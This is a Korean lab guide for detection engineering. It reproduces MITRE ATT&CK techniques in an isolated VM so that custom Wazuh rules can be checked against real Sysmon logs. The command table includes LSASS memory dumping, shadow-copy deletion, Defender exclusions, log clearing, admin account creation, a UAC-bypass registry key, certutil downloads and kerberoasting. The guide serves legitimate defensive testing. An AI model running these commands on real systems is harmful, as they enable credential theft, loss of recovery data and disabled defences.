# 랩 실로그 만들기 + 실환경 Wazuh 확인

**격리된 랩 VM 에서만.** 시작 전에 스냅샷. 일부 명령(comsvcs MiniDump, Defender 끄기)은 Defender 가 막거나 경보를 낸다 — 그것도 기록할 결과다.

## 0. 준비

- Windows 10/11 VM + Sysmon(구성: SwiftOnSecurity 또는 olafhartong/sysmon-modular) + Wazuh 에이전트 4.9
- 에이전트 `ossec.conf` 에 Sysmon · Security · System 채널 수집
- 매니저 `ossec.conf` 의 `<global>` 에 `<logall_json>yes</logall_json>` (archives.json 에 모든 이벤트 저장)
- `0910-attack_detection_rules.xml` 을 매니저 `/var/ossec/etc/rules/` 에 넣고 재시작
- 각 명령에 **표식**을 넣는다 (예: 주석 `#ZEN-T1490`, 파일 이름 `zen_t1490`) → `extract_real.py --grep` 으로 정확히 뽑힘

## 1. 재현 명령 (무해한 변형)

| 룰 | 명령 (관리자 PowerShell) | 비고 |
|---|---|---|
| T1059.001 | `powershell -enc VwByAGkAdABlAC0ASABvAHMAdAAgAFoARQBOAA==` | `Write-Host ZEN` 인코딩 |
| T1003.001 access | Sysinternals `procdump64 -ma lsass.exe C:\zen\l.dmp` | Defender 차단 가능 — 차단돼도 Sysmon 10 은 남는지 확인 |
| T1003.001 comsvcs | `rundll32 C:\Windows\System32\comsvcs.dll, MiniDump (Get-Process lsass).Id C:\zen\c.dmp full` | 위와 같음 |
| T1547.001 | `reg add HKCU\Software\Microsoft\Windows\CurrentVersion\Run /v ZEN /d C:\Users\Public\zen.exe /f` | 끝나면 삭제 |
| T1053.005 | `schtasks /create /sc once /st 23:59 /tn ZEN /tr "powershell -c echo zen"` | `schtasks /delete /tn ZEN /f` |
| T1543.003 | `sc.exe create ZENsvc binPath= "cmd.exe /c echo zen"` | `sc.exe delete ZENsvc` |
| T1136.001 | `net user zen_tmp P@ssw0rd!23 /add` | `net user zen_tmp /delete` |
| T1098 | `net localgroup Administrators zen_tmp /add` | |
| T1685.005 | `wevtutil cl Application` | Security 대신 Application |
| T1110.001 | Kali: `hydra -l administrator -P small.txt rdp://<VM>` 또는 SMB 15회 | 계정 잠금 정책 확인 |
| T1218.005 | `mshta vbscript:Close(Execute("CreateObject(""WScript.Shell"").Run ""calc"""))` | |
| T1105 | `certutil -urlcache -split -f http://<kali>:8000/zen.txt C:\zen\zen.txt` | Kali 에서 `python3 -m http.server` |
| T1490 | `vssadmin list shadows` 후 **테스트용 스냅샷만** `vssadmin delete shadows /shadow={ID} /quiet` | `/all` 금지 |
| T1685 | `Add-MpPreference -ExclusionPath C:\zen` | `Remove-MpPreference -ExclusionPath C:\zen` |
| T1087.002 | `net group "domain admins" /domain`, `nltest /dclist:lab.local` | 도메인 가입 VM (windows-server-ad-lab) |
| T1021.002 | Sysinternals `psexec \\<VM2> -s cmd /c echo zen` | VM 두 대 |
| T1548.002 | `reg add HKCU\Software\Classes\ms-settings\shell\open\command /ve /d calc.exe /f` 후 삭제 | fodhelper 는 실행하지 않아도 레지스트리 이벤트로 충분 |
| T1558.003 | DC 에 SPN 계정(`setspn -a MSSQL/zen svc_sql`) → `Rubeus kerberoast /tgtdeleg` 대신 `Add-Type -AssemblyName System.IdentityModel; New-Object System.IdentityModel.Tokens.KerberosRequestorSecurityToken -ArgumentList MSSQL/zen` | 계정을 RC4 허용으로 둬야 0x17 |

같은 기법을 [Atomic Red Team](https://github.com/redcanaryco/atomic-red-team) 으로도 돌려 보면 좋다
(`Invoke-AtomicTest T1490 -ShowDetailsBrief` 로 테스트 목록부터 확인 — 번호를 외워서 쓰지 말 것).

## 2. 테스트로 고정

```bash
docker exec single-node-wazuh.manager-1 cat /var/ossec/logs/archives/archives.json > archives.json
python extract_real.py archives.json --rule T1490_shadow_copy_deletion --kind tp --grep "vssadmin"
python run_tests.py      # TEST_RESULTS.md 의 tp 칸에 (real N) 이 붙는다
```

**실로그가 룰에 안 걸리면 그게 가장 값진 결과다.** 룰을 고치기 전에 이벤트를 그대로 tp_real 로 저장하고, 왜 안 걸렸는지
(필드 이름 차이, 경로 표기, Sysmon 구성에서 이벤트가 꺼져 있음…) TUNING_LOG 에 적은 뒤 고친다.

## 3. 실환경 Wazuh 발동 확인 (검증 5단계)

```bash
docker exec single-node-wazuh.manager-1 sh -c \
  "grep -o '\"rule\":{[^}]*\"id\":\"1003[01][0-9]\"' /var/ossec/logs/alerts/alerts.json | sort | uniq -c"
```

- 룰 ID 가 나오면 ✅. archives 에는 있는데 alerts 에 없으면 → 기본 Sysmon 룰(92xxx)이 먼저 걸렸는지
  `grep '<표식>' alerts.json` 으로 어떤 룰이 대신 걸렸는지 확인. 대신 걸렸다면 그 기본 룰 ID 를 `if_sid` 가 아니라
  `<if_group>` 으로 이어 받거나, 기본 룰을 `overwrite="yes"` 로 고치는 방법 중 하나를 고르고 이유를 적는다.
- 결과는 rules/README.md 의 검증 단계 표 5행에 숫자로 갱신.
